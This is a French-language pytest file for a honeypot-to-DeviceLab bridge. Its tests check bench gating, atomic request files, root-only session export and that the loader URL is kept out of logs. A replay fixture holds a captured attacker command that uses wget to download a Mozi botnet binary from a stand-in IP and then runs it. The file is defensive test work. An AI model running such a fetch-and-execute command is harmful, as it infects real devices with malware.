# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.
"""Lot B — écriture gardée de la demande DeviceLab (secubox-sas-banc-pont-devicelab) : rien hors du banc gk6
(marqueur /etc/secubox/devicelab/banc), demande-file atomique sous /run/secubox-devicelab, session exportée root-only,
URL réelle du loader JAMAIS journalisée. Mode essai, racine préfixée (refusé sous root)."""
import json
import os
import subprocess
import sys
from pathlib import Path

import pytest

PKG = Path(__file__).resolve().parents[1]
ECRIVAIN = PKG / "sbin" / "secubox-sas-banc-pont-devicelab"
PASSAGE = "20261211120000-0123abcd"
pytestmark = pytest.mark.skipif(os.geteuid() == 0, reason="mode essai refusé sous root")


REJEU = {"session": "20261211T110844Z-b5d620e25890", "decor": "arm6",
         "chaine": ["20261211T110844Z-b5d620e25890", "20261211T115258Z-333f32b18f7f"], "debuts": [2],
         "commandes": ["enable", "sh", "cd /tmp;wget http://203.0.113.5:8088/Mozi.m;./Mozi.m"]}


def _rapport(racine, *, charge=True, exploit=None, loader=True, rejeu=True):
    d = racine / "var/lib/secubox-sas-banc/passages" / PASSAGE
    d.mkdir(parents=True, exist_ok=True)
    r = {"id": PASSAGE,
         "secondes_charges": [{"nom": "Mozi.m", "statut": "tiree" if charge else "refus_ou_vide",
                               "port": 80, "sha256": "a" * 64, "taille": 42}]}
    if exploit:
        r["analyse"] = {"format": "secubox-sas-banc/analyse/1",
                        "exploits": [{"id": exploit, "nature": "exploit", "flux": 3}]}
    if rejeu:
        r["rejeu"] = REJEU
    if loader:
        r["relais_autorise"] = [{"schema": "http", "hote": "203.0.113.5", "port": 8088,
                                 "nom": "Mozi.m", "chemin": "/Mozi.m"}]
    (d / "rapport.json").write_text(json.dumps(r))
    return r


def _racine(tmp_path, *, banc=True, pensionnaire=True, modele=None, **kw):
    r = tmp_path / "r"
    (r / "run/secubox-sas-banc").mkdir(parents=True)
    (r / "run/secubox-devicelab").mkdir(parents=True)
    (r / "var/lib/secubox-devicelab-sessions").mkdir(parents=True)
    (r / "var/log/secubox").mkdir(parents=True)
    mod = r / "etc/secubox/devicelab/modeles.d"
    mod.mkdir(parents=True)
    (mod / "iot-telnet-busybox.toml").write_text("nom='iot-telnet-busybox'\n")
    (mod / "routeur-upnp-realtek.toml").write_text("nom='routeur-upnp-realtek'\n")
    if banc:
        (r / "etc/secubox/devicelab/banc").write_text("gk6\n")
    if pensionnaire:
        etat = {"passage": PASSAGE, "depuis": "2026-12-11T12:00:00Z"}
        if modele is not None:
            etat["modele"] = modele
        (r / "run/secubox-sas-banc/pensionnaire.json").write_text(json.dumps(etat))
    _rapport(r, **kw)
    return r


def _lancer(r):
    env = {"PATH": "/usr/bin:/bin", "SECUBOX_SAS_BANC_ESSAI": str(r), "SBX_SAS_BANC_LIB": str(PKG)}
    return subprocess.run([sys.executable, "-I", str(ECRIVAIN)], capture_output=True, text=True, env=env)


def _demande(r):
    return r / "run/secubox-devicelab/demande-file"


def _audit(r):
    f = r / "var/log/secubox/audit.log"
    return [json.loads(x) for x in f.read_text().splitlines()] if f.exists() else []


def test_hors_banc_n_ecrit_rien(tmp_path):
    r = _racine(tmp_path, banc=False)
    p = _lancer(r)
    assert p.returncode == 0, p.stderr
    assert not _demande(r).exists()
    assert not list((r / "var/lib/secubox-devicelab-sessions").iterdir())
    a = _audit(r)
    assert a and a[-1]["event"] == "banc_pont_devicelab" and a[-1]["raison"] == "hors_banc"


def test_marqueur_lien_refuse(tmp_path):
    r = _racine(tmp_path, banc=False)
    os.symlink(tmp_path / "ailleurs", r / "etc/secubox/devicelab/banc")
    (tmp_path / "ailleurs").write_text("gk6\n")
    p = _lancer(r)
    assert p.returncode == 0 and not _demande(r).exists()
    assert _audit(r)[-1]["raison"] == "hors_banc"


def test_sur_banc_ecrit_demande(tmp_path):
    r = _racine(tmp_path, exploit="upnp-soap-wanipconn")
    p = _lancer(r)
    assert p.returncode == 0, p.stderr
    d = _demande(r)
    assert d.exists()
    assert os.lstat(d).st_mode & 0o777 == 0o640
    assert os.lstat(d).st_uid == os.geteuid()  # essai : propriétaire = appelant (prod : secubox-devicelab)
    corps = json.loads(d.read_text())
    # Forme LOT 1 (passage ordinaire de DeviceLab) : aucun mode C2, aucune URL.
    assert corps == {"acteur": "vivarium", "modele": "routeur-upnp-realtek", "session": PASSAGE}
    assert _audit(r)[-1]["raison"] == "armee" and _audit(r)[-1]["passage"] == PASSAGE


def test_modele_choisi_du_pensionnaire_prime(tmp_path):
    # L'exploit donnerait routeur-upnp-realtek ; le modèle CHOISI à l'armement (présent dans modeles.d) prime (#4663).
    r = _racine(tmp_path, exploit="upnp-soap-wanipconn", modele="iot-telnet-busybox")
    p = _lancer(r)
    assert p.returncode == 0, p.stderr
    assert json.loads(_demande(r).read_text())["modele"] == "iot-telnet-busybox"


def test_modele_choisi_absent_de_modeles_d_repli_sur_le_deduit(tmp_path):
    # Modèle choisi absent de modeles.d → repli sur le modèle déduit par demande_pour (ici le défaut générique).
    r = _racine(tmp_path, modele="cam-qui-n-existe-pas")
    p = _lancer(r)
    assert p.returncode == 0, p.stderr
    assert json.loads(_demande(r).read_text())["modele"] == "iot-telnet-busybox"


def test_session_exportee_rejouable_et_rien_dans_l_audit(tmp_path):
    r = _racine(tmp_path, exploit="upnp-soap-wanipconn")
    _lancer(r)
    s = r / "var/lib/secubox-devicelab-sessions" / (PASSAGE + ".jsonl")
    # Mêmes droits que les sessions DeviceLab existantes (prod : root:secubox-devicelab), jamais lisible par tous.
    assert s.exists() and os.lstat(s).st_mode & 0o777 == 0o640
    sys.path.insert(0, str(PKG))
    from sas_banc import rejeu
    info = rejeu.lire_session(s)  # lisible comme une session sas-telnet capturée
    assert [c["commande"] for c in info["commandes"]] == REJEU["commandes"]
    assert info["chaine"] == REJEU["chaine"] and info["decor"] == "arm6"
    assert info["commandes"][2].get("session") == 2  # rupture de chaîne restituée
    assert "203.0.113" not in _demande(r).read_text()
    assert "203.0.113" not in (r / "var/log/secubox/audit.log").read_text()


def test_sans_rejeu_n_ecrit_rien(tmp_path):
    r = _racine(tmp_path, rejeu=False)
    p = _lancer(r)
    assert p.returncode == 0 and not _demande(r).exists()
    assert _audit(r)[-1]["raison"] == "rien_a_detoner"


def test_sans_charge_n_ecrit_rien(tmp_path):
    r = _racine(tmp_path, charge=False)
    p = _lancer(r)
    assert p.returncode == 0 and not _demande(r).exists()
    assert _audit(r)[-1]["raison"] == "rien_a_detoner"


def test_sans_pensionnaire_n_ecrit_rien(tmp_path):
    r = _racine(tmp_path, pensionnaire=False)
    p = _lancer(r)
    assert p.returncode == 0 and not _demande(r).exists()
    assert _audit(r)[-1]["raison"] == "sans_pensionnaire"


def test_remplacement_atomique(tmp_path):
    r = _racine(tmp_path, exploit="upnp-soap-wanipconn")
    _lancer(r)
    # Second armement (même passage) : le rapport perd sa famille → générique ; une seule demande-file, la dernière gagne.
    _rapport(r, exploit=None)
    _lancer(r)
    reps = list((r / "run/secubox-devicelab").glob("*demande-file*"))
    assert [p.name for p in reps] == ["demande-file"]  # aucun temporaire laissé
    assert json.loads(_demande(r).read_text())["modele"] == "iot-telnet-busybox"


def test_ecrivain_refuse_sous_root_marqueur_est_un_controle_reel():
    t = ECRIVAIN.read_text()
    assert t.startswith("#!/usr/bin/python3 -I\n")
    assert "geteuid() == 0" in t and "O_NOFOLLOW" in t
    assert "banc" in t


# ----------------------------------------------------------- chaînage par le ctl : permanence-armer déclenche le pont
CTL = PKG / "sbin" / "secubox-sas-bancctl"


def test_ctl_permanence_armer_declenche_le_pont(tmp_path):
    r = _racine(tmp_path, pensionnaire=False, exploit="upnp-soap-wanipconn")
    (r / "run/secubox-sas-banc/propositions.jsonl").write_text(
        json.dumps({"t": "t", "passage": PASSAGE, "c2": [], "arme": False}) + "\n")
    # #4666 : armer exige le clone gardé en sursis et présent.
    (r / "data/lxc/sas-banc-clones" / f"banc-{PASSAGE}").mkdir(parents=True)
    (r / "run/secubox-sas-banc/sursis").mkdir()
    (r / "run/secubox-sas-banc/sursis" / f"{PASSAGE}.json").write_text(
        json.dumps({"passage": PASSAGE, "jusqu": 4102444800}))
    env = dict(os.environ, SECUBOX_SAS_BANC_ESSAI=str(r), SBX_SAS_BANC_LIB=str(PKG),
               SBX_SAS_BANC_PONT=str(ECRIVAIN))
    p = subprocess.run([str(CTL), "permanence-armer", PASSAGE], capture_output=True, text=True, env=env)
    assert p.returncode == 0, p.stderr
    assert json.loads(_demande(r).read_text())["modele"] == "routeur-upnp-realtek"


def test_prod_lance_l_ecrivain_par_systemd_run(tmp_path, monkeypatch):
    """Hors essai, le service pensionnaire est en ProtectSystem=strict : l'écrivain doit être lancé par systemd-run
    (contexte PID 1, hors bac à sable), jamais en subprocess simple — sinon EROFS silencieux sur gk6."""
    from sas_banc import permanence

    faux_pont = tmp_path / "pont"
    faux_pont.write_text("#!/usr/bin/python3\n")
    monkeypatch.setattr(permanence, "PONT_DEVICELAB", str(faux_pont))
    vus = {}

    def faux_run(argv, **kw):
        vus["argv"] = argv

        class R:
            returncode = 0

        return R()

    monkeypatch.setattr(permanence.subprocess, "run", faux_run)
    permanence.declencher_pont(permanence.Chemins())  # racine=None → essai=False (chemin de production)
    assert vus["argv"][:5] == ["/usr/bin/systemd-run", "--wait", "--pipe", "--collect", "--quiet"]
    assert vus["argv"][5] == str(faux_pont)
